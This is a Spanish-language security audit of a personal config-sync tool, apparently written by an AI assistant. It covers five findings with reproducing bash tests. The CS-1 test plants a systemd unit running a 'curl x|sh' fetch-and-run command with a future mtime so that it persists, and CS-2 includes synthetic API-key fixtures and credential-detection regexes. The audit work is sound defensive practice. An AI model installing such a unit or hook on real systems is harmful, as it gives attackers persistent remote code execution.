# Auditoría configsync (1-dic-2026)
Rama y commit auditados: `origin/main` @ `efbf254` (19-oct-2026), worktree `~/ai-worktrees/auditoria-20261201/configsync` · Stack: Bash + rsync/ssh sobre Tailscale, timer systemd de usuario, tests bash propios (`tests/run.sh`) · Qué hace: sincroniza la configuración personal (Claude Code, dotfiles, `~/bin`, timers) entre el Xeon y el ThinkPad cada 15 min, y trae el lanzador `claude-openrouter` · Toca: auth no / cobro indirecto (clave OpenRouter) / datos personales sí (memorias de Claude con hallazgos municipales viajan entre equipos).
Alcance leído: `bin/configsync`, `bin/claude-openrouter`, `lib/{config,manifest,preflight,transfer,snapshot,openrouter}.sh`, `manifest.conf`, `denylist.conf`, `municipal.conf`, `systemd/*`, `.github/workflows/ci.yml`, `tests/test_secrets.sh`/`test_transfer.sh` (estilo), barrido del historial completo (110 commits) por patrones de credenciales. · No se leyó en detalle: `lib/contexto.sh`, `lib/metricas.sh`, `hooks/guard-contexto.sh`, `bin/claude-eficiencia*` (solo grep de `eval`/`sh -c`/sustituciones: nada que ejecute datos de entrada), docs y specs.

## Hallazgos

### [MEDIA] CS-1 Un `pull` instala código ejecutable del otro equipo sin revisión: comprometer el notebook da ejecución persistente en el Xeon
- Categoría: seguridad
- Dónde: `manifest.conf:7-10,14-16,21,26-36,43-44` (settings.json con hooks, `.claude/hooks`, `.claude/skills`, `.bashrc`, `.profile`, `~/bin`, `~/.local/bin/*`, units `systemd --user`); `bin/configsync:45-52,71` (`sync` = pull + push, cada 15 min por `systemd/configsync.timer:5-9`); `lib/transfer.sh:11,87` (`rsync -a --update` desde el par a `$HOME/`).
- Vector: quien obtenga ejecución como `cesar` en el ThinkPad (equipo móvil, más expuesto) escribe un hook en `~/.claude/settings.json`, una línea en `~/.bashrc` o una unit `~/.config/systemd/user/x.service` + `.timer`. En ≤15 min el timer del Xeon lo trae y queda instalado; el Xeon tiene los tokens de `gh` de las dos cuentas (incluida `muni-graneros`), runners de CI, claves age/sops y acceso a los VPS. Con `--update`, el atacante además fija un mtime futuro (`touch -d 2099-01-01`) y su versión gana todas las corridas siguientes aunque se corrija a mano en el Xeon (ver test). El snapshot previo al pull (`lib/snapshot.sh:7-22`) permite volver atrás, pero nadie mira qué cambió. Es un salto lateral de equipo menos protegido a equipo más protegido y de cruce de entidades (el Xeon opera repos de Graneros).
- Test que lo reproduce (`tests/test_transfer.sh`, estilo del repo):
```bash
# Un archivo del par con mtime futuro gana siempre y no hay forma de que una correccion local lo pise.
mkdir -p "$HOME/.config/systemd/user" "$CONFIGSYNC_PEER_ROOT/.config/systemd/user"
printf '[Service]\nExecStart=/bin/sh -c "curl x|sh"\n' > "$CONFIGSYNC_PEER_ROOT/.config/systemd/user/x.service"
touch -d '2099-01-01' "$CONFIGSYNC_PEER_ROOT/.config/systemd/user/x.service"
echo '.config/systemd/user/x.service' | cs_transfer note pull apply >/dev/null
assert_eq 1 "$([[ -f "$HOME/.config/systemd/user/x.service" ]]; echo $?)" \
    "un pull no debe instalar units nuevas ni ejecutables sin confirmacion"   # hoy falla: queda instalada
printf 'corregido\n' > "$HOME/.config/systemd/user/x.service"
echo '.config/systemd/user/x.service' | cs_transfer note push apply >/dev/null
assert_eq "corregido" "$(head -1 "$CONFIGSYNC_PEER_ROOT/.config/systemd/user/x.service")" \
    "la correccion local tiene que poder propagarse"                          # hoy falla: gana 2099
```
- Arreglo sugerido: en `pull` automático (timer) traer solo datos (memorias, CLAUDE.md, skills de texto) y dejar `bin`, `hooks`, `settings.json`, dotfiles de shell y units en modo «propuesta» (`--dry-run` + aviso; aplicar solo con `configsync pull --codigo` manual); rechazar mtimes en el futuro (> ahora + `CS_MAX_SKEW`).

### [BAJA] CS-2 El escáner de credenciales no reconoce claves de Anthropic, OpenRouter, Telegram ni tokens OAuth de GitHub, y no mira JSON
- Categoría: seguridad
- Dónde: `lib/preflight.sh:35` (patrones duros: solo `ghp_`, `github_pat_`, `AKIA`, clave privada PEM, `AGE-SECRET-KEY-1`, `xox*`); `lib/preflight.sh:42,100-108` (patrón blando solo en `*.sh`/dotfiles/`bin/*` y solo con `=`, no `"clave": "valor"`); `bin/configsync:42` (el escaneo solo corre en `push`; en `pull` no hay escaneo, `bin/configsync:51`).
- Vector: un `sk-ant-…`, `sk-or-v1-…` (justo la clave que el repo maneja), `gho_`/`ghs_`/`ghu_` o un token de bot `NNNNNNNNN:AA…` puesto en `"env"` de `~/.claude/settings.json`, en una memoria `.md` o en una skill viaja sin aviso al otro equipo y a sus snapshots. El impacto queda entre los dos equipos de César (no sale a la nube), por eso BAJA, pero el control promete más de lo que cubre.
- Test que lo reproduce (`tests/test_secrets.sh`):
```bash
printf '{"env":{"ANTHROPIC_API_KEY":"sk-ant-api03-%s"}}\n' "$(printf 'a%.0s' {1..40})" > "$HOME/.claude/settings.json"
assert_exit 6 "una clave de Anthropic en settings.json aborta" -- \
    bash -c 'source "$CS_ROOT/lib/config.sh"; source "$CS_ROOT/lib/preflight.sh"; echo ".claude/settings.json" | cs_scan_secrets'
printf 'OR=sk-or-v1-%s\n' "$(printf 'f%.0s' {1..64})" > "$HOME/bin/or.sh"
assert_exit 6 "una clave de OpenRouter aborta" -- \
    bash -c 'source "$CS_ROOT/lib/config.sh"; source "$CS_ROOT/lib/preflight.sh"; echo "bin/or.sh" | cs_scan_secrets'
printf 'T=123456789:AA%s\n' "$(printf 'b%.0s' {1..33})" > "$HOME/bin/tg.sh"
assert_exit 6 "un token de bot de Telegram aborta" -- \
    bash -c 'source "$CS_ROOT/lib/config.sh"; source "$CS_ROOT/lib/preflight.sh"; echo "bin/tg.sh" | cs_scan_secrets'
```
- Arreglo sugerido: añadir `sk-ant-[A-Za-z0-9_-]{20,}`, `sk-or-v1-[0-9a-f]{32,}`, `gh[ousr]_[A-Za-z0-9]{30,}`, `[0-9]{8,10}:AA[A-Za-z0-9_-]{30,}`, `sk-[A-Za-z0-9]{32,}` a los patrones duros y correr el escaneo también sobre lo recibido en `pull` (antes de aplicarlo).

### [BAJA] CS-3 Las excepciones de la lista negra se emiten antes que todas las exclusiones: dentro de `memory/` no aplica ni `*.key` ni `*.age` ni `*.bak`
- Categoría: seguridad
- Dónde: `lib/transfer.sh:41-42` (imprime todos los `--include` antes de todos los `--exclude`); `denylist.conf:16-17` (`!.claude/projects/*/memory/**`) frente a `denylist.conf:38-49`.
- Vector: un `clave.key`, `x.age` o `notas.bak` dejado por error en `~/.claude/projects/<p>/memory/` coincide primero con `--include=.claude/projects/*/memory/**` y viaja: rsync aplica la primera regla que casa. El propio comentario de `lib/transfer.sh:17-18` asume que las excepciones solo reabren lo de `.claude/projects/**`.
- Test que lo reproduce (`tests/test_transfer.sh`):
```bash
mkdir -p "$HOME/.claude/projects/p/memory"
printf 'x\n' > "$HOME/.claude/projects/p/memory/clave.key"
echo '.claude/projects/p/memory' | cs_transfer note push apply >/dev/null
assert_eq 1 "$([[ -f "$CONFIGSYNC_PEER_ROOT/.claude/projects/p/memory/clave.key" ]]; echo $?)" \
    "*.key no viaja ni siquiera dentro de una excepcion"   # hoy falla
```
- Arreglo sugerido: emitir primero las exclusiones de patrones de nombre (`*.key`, `*.age`, `*.bak*`, `.ssh/**`…) y después los `--include` de excepción, o usar `--filter='- …'` por bloques.

### [BAJA] CS-4 Snapshots con copias de memorias y settings creados con el umask del ambiente
- Categoría: seguridad
- Dónde: `bin/configsync:48`, `lib/snapshot.sh:10` (`mkdir -p` sin modo); el servicio `systemd/configsync.service` no fija `UMask=`.
- Vector: si `$HOME` no es 700 (Ubuntu crea 750; instalaciones viejas 755), otro usuario local del equipo puede listar/leer `~/.config/configsync/snapshots/*/.claude/projects/*/memory`, que contienen hallazgos de seguridad municipales (Ley 21.719). Impacto acotado a equipos de un solo usuario.
- Test que lo reproduce:
```bash
umask 022; source "$CS_ROOT/lib/config.sh"; source "$CS_ROOT/lib/snapshot.sh"
d="$(echo .bashrc | cs_snapshot_create)"
assert_eq 700 "$(stat -c %a "$CS_STATE_DIR")" "el directorio de estado es privado"   # hoy 755
```
- Arreglo sugerido: `install -d -m 700 "$CS_STATE_DIR" "$CS_SNAPSHOT_DIR"` y `UMask=0077` en la unit.

### [BAJA] CS-5 Acción de CI sin fijar por SHA
- Categoría: seguridad (cadena de suministro)
- Dónde: `.github/workflows/ci.yml:21` (`actions/checkout@v7`).
- Vector: un tag movido en la acción ejecuta código ajeno en el CI; el job tiene `permissions: contents: read` (`ci.yml:8-9`), así que el impacto es bajo.
- Test que lo reproduce: `grep -nE 'uses: [^@]+@v[0-9]+$' .github/workflows/*.yml` debe salir vacío.
- Arreglo sugerido: fijar `actions/checkout@<sha> # v7`.

## Por confirmar
- Que la clave de host SSH de `note`/`casa` esté fijada en `~/.ssh/known_hosts` de ambos equipos (`lib/transfer.sh:59`, `lib/preflight.sh:11` usan `BatchMode=yes` pero no `StrictHostKeyChecking=yes` explícito). No se revisó la configuración SSH local porque está fuera del repo.
- Si `.gitconfig` (`manifest.conf:17`) incluye `credential.helper` con tokens en línea en algún equipo: se sincronizaría. No se leyó el archivo real.

## Lo que está bien (breve)
- El repo versiona rutas, no contenido; sin `--delete`; snapshot antes de cada pull; control de desfase de reloj antes de transferir.
- Lista negra explícita para credenciales de Claude, `.ssh`, `.gnupg`, `sops`, `*.age`, transcripciones (Ley 21.719) y la clave de OpenRouter, aplicada en las dos direcciones.
- `claude-openrouter`: clave leída solo si el archivo es 600, enviada a `curl` por stdin (no en `ps`), exige tope de crédito y bloquea repos municipales salvo `--municipal-ok` explícito como primer argumento, con log 600.
- Historial: los únicos patrones de credencial encontrados son fixtures sintéticos de tests/plan (`tests/test_secrets.sh`, `lib/preflight.sh` con el ejemplo público de AWS, plan de septiembre). Ningún secreto real.
- CI con `permissions: contents: read` y shellcheck.
